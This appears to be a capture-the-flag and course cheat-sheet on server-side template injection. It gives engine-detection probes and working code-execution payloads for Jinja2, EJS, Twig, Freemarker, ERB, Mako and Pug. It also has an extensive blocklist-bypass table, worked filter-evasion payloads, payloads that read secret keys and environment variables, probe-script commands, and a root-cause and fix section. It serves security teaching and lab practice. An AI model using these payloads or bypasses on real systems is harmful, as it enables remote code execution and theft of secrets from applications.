# Server-Side Template Injection (CWE-94 / CWE-1336)

**Signs**: "template", "custom header/greeting/design/card", "use {{name}} placeholders", email
templates, preview pages. Input reflected *after* being rendered. Hint "the page obeys your marks",
"the design keeps the house".

## 1. Detect (math is the discriminator vs XSS)
Send each; whichever renders `49` (or `7777777`) tells you the engine:
```
{{7*7}}   ${7*7}   <%= 7*7 %>   #{7*7}   {{7*'7'}}   ${{7*7}}   @(7*7)   {7*7}   [[7*7]]
```
| Result | Engine |
|---|---|
| `{{7*7}}`=49, `{{7*'7'}}`=`7777777` | **Jinja2** (Python/Flask) |
| `{{7*7}}`=49, `{{7*'7'}}`=49 | Twig (PHP) |
| `<%= 7*7 %>`=49 | **EJS** (Node) / ERB (Ruby) |
| `${7*7}`=49 | Freemarker / Velocity / Thymeleaf (Java), Mako |
| `#{7*7}`=49 | Pug/Jade, Ruby interpolation |
| `{{=7*7}}` | doT / Handlebars-ish |
Fingerprint the stack too ([fingerprinting](../01-recon/fingerprinting.md)).
`python scripts/injection/ssti_probe.py "$T/report" --data 'header=FUZZ'`

## 2. RCE payloads

**Jinja2**
```
{{ cycler.__init__.__globals__.os.popen('cat /flag/flag').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ get_flashed_messages.__globals__.__builtins__.open('/flag/flag').read() }}
```
Filters on `_`/`.`/`[`: use `|attr('\x5f\x5fglobals\x5f\x5f')`, `request.args.x` indirection.
Also leak config: `{{ config }}`, `{{ config.SECRET_KEY }}`.

**EJS (Node)**
```
<%= process.getBuiltinModule('child_process').execSync('cat /flag/flag').toString() %>   (Node ≥ 20.16)
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>    (CommonJS)
<%= require('child_process').execSync('id') %>                                          (if require in scope)
```
**Twig**: `{{['cat /flag/flag']|filter('system')}}`, `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
**Freemarker**: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
**ERB**: `<%= `cat /flag/flag` %>`  **Mako**: `${__import__('os').popen('id').read()}`
**Pug**: `#{global.process.mainModule.require('child_process').execSync('id')}`

Automated: SSTImap / tplmap → [tools/sstimap.md](../tools/sstimap.md).

## 3. Is the payload failing because of a filter, or because it's wrong?

`(render failed)`, an empty note or a generic error after `{{7*7}}` worked means **one piece** of
your chain broke. Do not guess — find which piece:

1. **How do errors look?** Send `{{1/0}}` and `{{nope.x.y}}`: that is what a *template error* looks
   like on this app. If a filter hit looks the same, you can't tell them apart from the output…
2. **…so test words as plain text.** Plain text (no `{{ }}`) can never make Jinja fail. If
   `abc popen xyz` comes back missing/"render failed"/stripped, the **filter** reacted to `popen`.
   Do this for `_ . [ ' | ~ \x attr request config self lipsum globals builtins import os popen
   system read open eval flag cat`.
3. **Build the chain one attribute at a time** and render each step; the first one that fails is
   what to replace:
   ```
   {{lipsum}}                                   <function generate_lorem_ipsum …>
   {{lipsum.__globals__|length}}                50
   {{lipsum.__globals__.os}}                    <module 'os' (frozen)>   ← (frozen) = Python ≥ 3.11
   {{lipsum.__globals__.os.popen}}              <function popen …>       ← FAIL here = "popen" filtered
   {{lipsum.__globals__.os.popen('id').read()}} uid=…
   ```
4. **Context check**: `{{config}}` → `<Config {…}>` = Flask `render_template_string` (`config`,
   `request`, `url_for`, `get_flashed_messages` exist). Empty output = plain `jinja2.Template`
   (only `lipsum`, `cycler`, `joiner`, `namespace`, `range`, `dict`, `self`) — `request.*` tricks
   won't work there.

Script that does 1–3 (also for stored/notice-board output via `--view`):
```bash
python scripts/injection/ssti_filter_probe.py "$T/post" --data "message=FUZZ" --view "$T/"           # what is blocked
python scripts/injection/ssti_filter_probe.py "$T/post" --data "message=FUZZ" --view "$T/" --chain   # where it breaks
python scripts/injection/ssti_filter_probe.py "$T/post" --data "message=FUZZ&c=cat /flag/flag" --view "$T/" \
    -p "{{ (lipsum.__globals__.os|attr('po'~'pen'))(request.form.c)|attr('re'~'ad')() }}"
```

## 4. Blocklist bypass (Jinja2) — rebuild the blocked piece

CWE-184 (*incomplete list of disallowed inputs*) in the hint = there **is** a blocklist and it has
holes. CWE-179 (*early validation*) = the check runs **before** the input is decoded/normalised →
send the blocked word encoded and let the app decode it after the check. All payloads below
were tested on Flask + Jinja2 3.1:

| Blocked | Replace with |
|---|---|
| a word (`popen`, `read`, `globals`…) as `.attr` | `\|attr('po'~'pen')` · `\|attr(['po','pen']\|join)` · `\|attr('nepop'\|reverse)` · `\|attr(dict(po=1,pen=1)\|join)` |
| a word, and the app decodes after checking (CWE-179) | `%70%6fpen`, `%72ead` (URL-decode), `&#112;open` (HTML-unescape), fullwidth `ｐｏｐｅｎ` (NFKC) — try which one the app decodes |
| a word, removed once (not rejected) | nest it: `popopenen` → `popen` |
| `_` / `__` | `'\x5f\x5fglobals\x5f\x5f'`, `'%c%c'\|format(95,95)~'globals'~'%c%c'\|format(95,95)`, `request.form.x` with `x=__globals__` in the POST body (or `request.args.x` with `?x=` on the URL, `request.cookies.x`) |
| `.` | `\|attr('x')` or `['x']`: `lipsum['__globals__']['os']` |
| `[` `]` | `\|attr()`, `.__getitem__('x')` (itself: `\|attr('__get'~'item__')('x')`) |
| quotes `'` `"` | `request.form.x` / `request.args.x`; `dict(popen=1)\|first`; `(lipsum\|string\|list)[n]` picks single characters |
| `{{` `}}` | `{% print(…) %}` · `{% if …%}x{% endif %}` (blind: true/false) |
| `os` | `cycler.__init__.__globals__.os`, `joiner…`, `namespace…`, `self.__init__.__globals__.__builtins__.__import__('o'~'s')` |
| `popen` / `system` / `subprocess` | read without running commands: `__builtins__.open('/flag/flag').read()`, `os.read(os.open('/flag/flag',0),200)`; list dirs: `os.listdir('/')`; env vars: `os.environ` |
| `builtins` / `import` | `lipsum.__globals__\|attr('__get'~'item__')('__bui'~'ltins__')` |
| `flag` / `cat` / `/flag` in the command | put the command in another field: `popen(request.form.c)` with `c=cat /flag/flag`; or `'/fl'~'ag/fl'~'ag'`; or shell tricks `c\at /fl?g/*` |
| output containing `flag{` is hidden | `…\|replace('flag','FL4G')`, `…\|reverse`, `…\|list\|join(' ')`, `base64` (`__import__('base64').b64encode(…)`) |

Worked examples (blocked: `popen read open builtins import config \x flag`):
```
{{ (lipsum.__globals__.os|attr('po'~'pen'))(request.form.c)|attr('re'~'ad')() }}            + body c=cat /flag/flag
{{ lipsum.__globals__.os.%70%6fpen(request.form.c).%72ead() }}                               (app URL-decodes after the check)
{{ (lipsum.__globals__|attr('__get'~'item__')('__bui'~'ltins__'))['op'~'en'](request.form.f)|list }}   + f=/flag/flag
{{ lipsum.__globals__.os.listdir('/') }}   {{ lipsum.__globals__.os.environ }}                    (where is the flag? env?)
```
Practice replica with a blocklist + early validation:
[challenges/midterm-2026/lab/mt4_noticeboard.py](../challenges/midterm-2026/lab/mt4_noticeboard.py).


Seen in: `inj3` (OpsBoard: Jinja2 report header), `inj6` (CardCraft: user-supplied EJS design),
midterm `mt4` (OpsMonitor: stored notice board + blocklist, CWE-179/184 →
[playbook](../challenges/midterm-2026/mt4-opsmonitor/README.md)).

## Why it happens
User input is placed **into the template source** and then rendered, instead of being passed as a
variable. The template engine evaluates `{{ … }}` / `<%= … %>` inside it, and template expressions
can reach Python/JS objects → code execution.
```python
render_template_string("<h1>Report: " + title + "</h1>")        # title = "{{7*7}}" → 49 → RCE
render_template_string("<h1>Report: {{ t }}</h1>", t=title)     # fixed: title is data
```
```js
ejs.render(userDesign, data)        // the user's "design" IS the template
```

## Fix
- Never build templates from user input; pass values as **context variables**.
- If users must write templates: a sandboxed/logic-less engine (Jinja2 `SandboxedEnvironment`,
  Mustache), run isolated.

**Explain it (exam)**: "Server-side template injection (CWE-1336/CWE-94): the report header is
concatenated into a Jinja2 template, so `{{7*7}}` renders 49 and
`{{config.__class__.__init__.__globals__['os'].popen('cat /flag/flag').read()}}` executes commands.
Fix: pass user input as template data."
